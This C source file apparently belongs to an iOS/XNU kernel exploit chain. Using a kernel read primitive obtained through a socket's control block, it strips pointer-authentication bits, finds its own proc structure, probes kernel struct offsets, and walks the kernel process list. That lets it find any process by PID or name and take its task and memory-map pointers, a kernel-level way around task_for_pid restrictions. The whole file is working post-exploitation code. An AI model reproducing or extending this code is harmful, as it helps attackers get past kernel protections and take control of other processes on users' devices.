#include "proc_walk.h"

#include <stdlib.h>
#include <string.h>
#include <sys/sysctl.h>
#include <sys/types.h>
#include <unistd.h>

#include "krw.h"

#define PROC_SCAN_SIZE 0x900
#define MAX_PROC_WALK 1024
#define PID_SANE_MAX 0x30000

static int g_pid_off = -1;
static int g_list_off = -1;

static bool is_kptr(uint64_t v) {
    return v != 0 && (v >> 40) == 0xffffff;
}

uint64_t proc_find_self(void) {
    uint64_t control_socket_addr =
        early_kread64(g_ctx.control_socket_pcb + g_ctx.offsets.inpcb_inp_socket);
    if (!control_socket_addr) {
        LOG_K("proc_find_self: no inp_socket");
        return 0;
    }
    uint64_t self_thread =
        early_kread64(control_socket_addr + g_ctx.offsets.socket_so_background_thread);
    if (!is_kptr(self_thread)) {
        LOG_K("proc_find_self: bad so_background_thread 0x%llx",
              (unsigned long long)self_thread);
        return 0;
    }
    uint64_t self_thread_ro = ds_xpaci(early_kread64(self_thread + g_ctx.offsets.thread_t_ro));
    if (!is_kptr(self_thread_ro)) {
        LOG_K("proc_find_self: bad t_ro 0x%llx (thread_t_ro offset?)",
              (unsigned long long)self_thread_ro);
        return 0;
    }
    uint64_t self_proc = ds_xpaci(early_kread64(self_thread_ro + g_ctx.offsets.thread_ro_proc));
    if (!is_kptr(self_proc)) {
        LOG_K("proc_find_self: bad proc 0x%llx", (unsigned long long)self_proc);
        return 0;
    }
    return self_proc;
}

uint64_t proc_task(uint64_t proc) {
    if (!is_kptr(proc)) {
        return 0;
    }
    uint64_t proc_ro = ds_xpaci(early_kread64(proc + g_ctx.offsets.proc_p_ro));
    if (!is_kptr(proc_ro)) {
        LOG_K("proc_task: bad p_ro 0x%llx", (unsigned long long)proc_ro);
        return 0;
    }
    uint64_t task = ds_xpaci(early_kread64(proc_ro + g_ctx.offsets.proc_ro_task));
    if (!is_kptr(task)) {
        LOG_K("proc_task: bad task 0x%llx", (unsigned long long)task);
        return 0;
    }
    return task;
}

void proc_dump_header(uint64_t proc, uint32_t size) {
    if (!is_kptr(proc)) {
        LOG_K("proc_dump_header: bad proc");
        return;
    }
    if (size > 0x200) {
        size = 0x200;
    }
    uint8_t buf[0x200];
    memset(buf, 0, sizeof(buf));
    if (!kread_length(proc, buf, size)) {
        LOG_K("proc_dump_header: read failed");
        return;
    }

    LOG_K("=== proc header dump base=0x%llx size=0x%x ===",
          (unsigned long long)proc, size);

    for (uint32_t i = 0; i + 8 <= size; i += 8) {
        uint64_t v = 0;
        memcpy(&v, buf + i, 8);
        const char *tag = "";
        if (is_kptr(v)) {
            tag = "  <KPTR>";
        } else if (v != 0) {
            tag = "  <data>";
        }
        LOG_K("  +%03x: %016llx%s", i, (unsigned long long)v, tag);
    }
}

bool proc_probe_layout(uint64_t self_proc, int self_pid) {
    if (!is_kptr(self_proc) || self_pid <= 0) {
        return false;
    }

    uint8_t buf[PROC_SCAN_SIZE];
    memset(buf, 0, sizeof(buf));
    if (!kread_length(self_proc, buf, sizeof(buf))) {
        LOG_K("proc_probe_layout: read failed");
        return false;
    }

    g_pid_off = -1;
    for (int off = 0; off + 4 <= PROC_SCAN_SIZE; off += 4) {
        int v = 0;
        memcpy(&v, buf + off, 4);
        if (v == self_pid) {
            g_pid_off = off;
            break;
        }
    }
    if (g_pid_off < 0) {
        LOG_K("proc_probe_layout: p_pid not found");
        return false;
    }
    LOG_K("proc_probe_layout: p_pid offset = 0x%x", g_pid_off);
    g_offsets.proc_p_pid = (uint64_t)g_pid_off;
    return true;
}

uint64_t proc_find_by_pid(int target_pid) {
    if (target_pid <= 0) {
        return 0;
    }
    int pid_off = (g_pid_off >= 0) ? g_pid_off : (int)g_ctx.offsets.proc_p_pid;
    int list_off = (g_list_off >= 0) ? g_list_off : (int)g_ctx.offsets.proc_p_list;
    if (pid_off <= 0 || list_off < 0) {
        LOG_K("proc_find_by_pid: bad offsets pid=0x%x list=0x%x", pid_off, list_off);
        return 0;
    }

    uint64_t self = g_ctx.self_proc;
    if (!is_kptr(self)) {
        return 0;
    }

    uint64_t cur = self;
    for (int i = 0; i < MAX_PROC_WALK; i++) {
        if (!KRW_ALIVE()) {
            return 0;
        }
        uint64_t blk_addr = cur + (uint64_t)(pid_off & ~0x1f);
        uint8_t tmp[EARLY_KRW_LENGTH];
        memset(tmp, 0, sizeof(tmp));
        if (!early_kread_checked(blk_addr, tmp, sizeof(tmp))) {
            return 0;
        }
        int pid = 0;
        memcpy(&pid, tmp + (pid_off & 0x1f), 4);
        if (pid == target_pid) {
            LOG_K("proc_find_by_pid: hit pid=%d @ 0x%llx (step %d)",
                  pid, (unsigned long long)cur, i);
            return cur;
        }

        uint64_t next = 0;
        if (!early_kread64_checked(cur + (uint64_t)list_off, &next)) {
            return 0;
        }
        if (!is_kptr(next) || next == cur || next == self) {
            break;
        }
        cur = next;
    }
    LOG_K("proc_find_by_pid: not found pid=%d", target_pid);
    return 0;
}

uint64_t proc_find_by_name(const char *needle) {
    if (!needle || !needle[0]) {
        return 0;
    }
    int list_off = (g_list_off >= 0) ? g_list_off : (int)g_ctx.offsets.proc_p_list;
    int name_off = (int)g_ctx.offsets.proc_p_name;
    if (list_off < 0 || name_off <= 0) {
        LOG_K("proc_find_by_name: bad offsets list=0x%x name=0x%x", list_off, name_off);
        return 0;
    }

    uint64_t self = g_ctx.self_proc;
    if (!is_kptr(self)) {
        return 0;
    }

    const uint32_t base = (uint32_t)(name_off & ~0x1f);
    const uint32_t slice = (uint32_t)name_off - base;
    uint8_t blk[0x80];

    uint64_t cur = self;
    for (int i = 0; i < MAX_PROC_WALK; i++) {
        if (!KRW_ALIVE()) {
            return 0;
        }
        if ((i % 50) == 0) {
            LOG_K("proc_find_by_name: scan %d/%d cur=0x%llx",
                  i, MAX_PROC_WALK, (unsigned long long)cur);
        }
        memset(blk, 0, sizeof(blk));
        if (!kread_length(cur + base, blk, 0x40)) {
            LOG_K("proc_find_by_name: read p_comm failed @ step %d", i);
            return 0;
        }
        char comm[18];
        memset(comm, 0, sizeof(comm));
        memcpy(comm, blk + slice, 17);
        comm[17] = '\0';

        if (comm[0] != '\0' && strstr(comm, needle) != NULL) {
            LOG_K("proc_find_by_name: hit '%s' @ 0x%llx (step %d)",
                  comm, (unsigned long long)cur, i);
            return cur;
        }

        uint64_t next = 0;
        if (!early_kread64_checked(cur + (uint64_t)list_off, &next)) {
            return 0;
        }
        if (!is_kptr(next) || next == cur || next == self) {
            break;
        }
        cur = next;
    }
    LOG_K("proc_find_by_name: not found '%s'", needle);
    return 0;
}

void proc_list_names(int limit) {
    uint64_t self = g_ctx.self_proc;
    if (!is_kptr(self)) {
        return;
    }
    int list_off = (g_list_off >= 0) ? g_list_off : (int)g_ctx.offsets.proc_p_list;
    int name_off = (int)g_ctx.offsets.proc_p_name;
    int pid_off = (g_pid_off >= 0) ? g_pid_off : (int)g_ctx.offsets.proc_p_pid;
    if (list_off < 0 || name_off <= 0) {
        return;
    }
    const uint32_t base = (uint32_t)(name_off & ~0x1f);
    const uint32_t slice = (uint32_t)name_off - base;
    uint8_t blk[0x80];

    LOG_K("=== proc name list (top %d) ===", limit);
    uint64_t cur = self;
    for (int i = 0; i < MAX_PROC_WALK && i < limit; i++) {
        if (!KRW_ALIVE()) {
            break;
        }
        memset(blk, 0, sizeof(blk));
        if (!kread_length(cur + base, blk, 0x40)) {
            break;
        }
        char comm[18];
        memset(comm, 0, sizeof(comm));
        memcpy(comm, blk + slice, 17);
        comm[17] = '\0';

        int pid = 0;
        if (pid_off > 0) {
            uint8_t pb[EARLY_KRW_LENGTH];
            memset(pb, 0, sizeof(pb));
            if (early_kread_checked(cur + (uint64_t)(pid_off & ~0x1f), pb, sizeof(pb))) {
                memcpy(&pid, pb + (pid_off & 0x1f), 4);
            }
        }
        LOG_K("  [%02d] pid=%d comm=%s", i, pid, comm[0] ? comm : "(empty)");

        uint64_t next = 0;
        if (!early_kread64_checked(cur + (uint64_t)list_off, &next)) {
            break;
        }
        if (!is_kptr(next) || next == cur || next == self) {
            break;
        }
        cur = next;
    }
}

int proc_pid_from_sysctl(const char *name_hint) {
    int mib[4] = {CTL_KERN, KERN_PROC, KERN_PROC_ALL, 0};
    size_t size = 0;
    if (sysctl(mib, 4, NULL, &size, NULL, 0) != 0) {
        LOG_K("sysctl size failed");
        return 0;
    }
    size += size / 8;
    void *buf = malloc(size);
    if (!buf) {
        return 0;
    }
    if (sysctl(mib, 4, buf, &size, NULL, 0) != 0) {
        free(buf);
        LOG_K("sysctl read failed");
        return 0;
    }

    int found = 0;
    int count = (int)(size / sizeof(struct kinfo_proc));
    struct kinfo_proc *kp = (struct kinfo_proc *)buf;
    for (int i = 0; i < count; i++) {
        const char *comm = kp[i].kp_proc.p_comm;
        if (name_hint == NULL || strstr(comm, name_hint) != NULL) {
            found = kp[i].kp_proc.p_pid;
            LOG_K("sysctl hit: pid=%d comm=%s", found, comm);
            break;
        }
    }
    free(buf);
    if (!found) {
        LOG_K("sysctl no match for '%s'", name_hint ? name_hint : "*");
    }
    return found;
}

uint64_t proc_task_for_pid(int target_pid) {
    uint64_t p = proc_find_by_pid(target_pid);
    if (!p) {
        return 0;
    }
    g_ctx.target_proc = p;
    uint64_t t = proc_task(p);
    if (!t) {
        return 0;
    }
    g_ctx.target_task = t;
    return t;
}

void proc_dump(uint64_t proc) {
    if (!is_kptr(proc)) {
        LOG_K("proc_dump: bad proc");
        return;
    }
    int pid_off = (g_pid_off >= 0) ? g_pid_off : (int)g_ctx.offsets.proc_p_pid;
    int list_off = (g_list_off >= 0) ? g_list_off : (int)g_ctx.offsets.proc_p_list;

    LOG_K("proc_dump @ 0x%llx", (unsigned long long)proc);
    if (pid_off > 0) {
        int pid = 0;
        uint64_t blk = proc + (uint64_t)(pid_off & ~0x1f);
        uint8_t tmp[EARLY_KRW_LENGTH];
        memset(tmp, 0, sizeof(tmp));
        if (early_kread_checked(blk, tmp, sizeof(tmp))) {
            memcpy(&pid, tmp + (pid_off & 0x1f), 4);
            LOG_K("  p_pid (0x%x) = %d", pid_off, pid);
        }
    }
    uint64_t task = proc_task(proc);
    LOG_K("  task = 0x%llx", (unsigned long long)task);
    if (task) {
        uint64_t map = ds_xpaci(early_kread64(task + g_ctx.offsets.task_map));
        LOG_K("  task->map = 0x%llx", (unsigned long long)map);
    }
    if (list_off >= 0) {
        uint64_t next = early_kread64(proc + (uint64_t)list_off);
        LOG_K("  p_list.le_next = 0x%llx", (unsigned long long)next);
    }
}
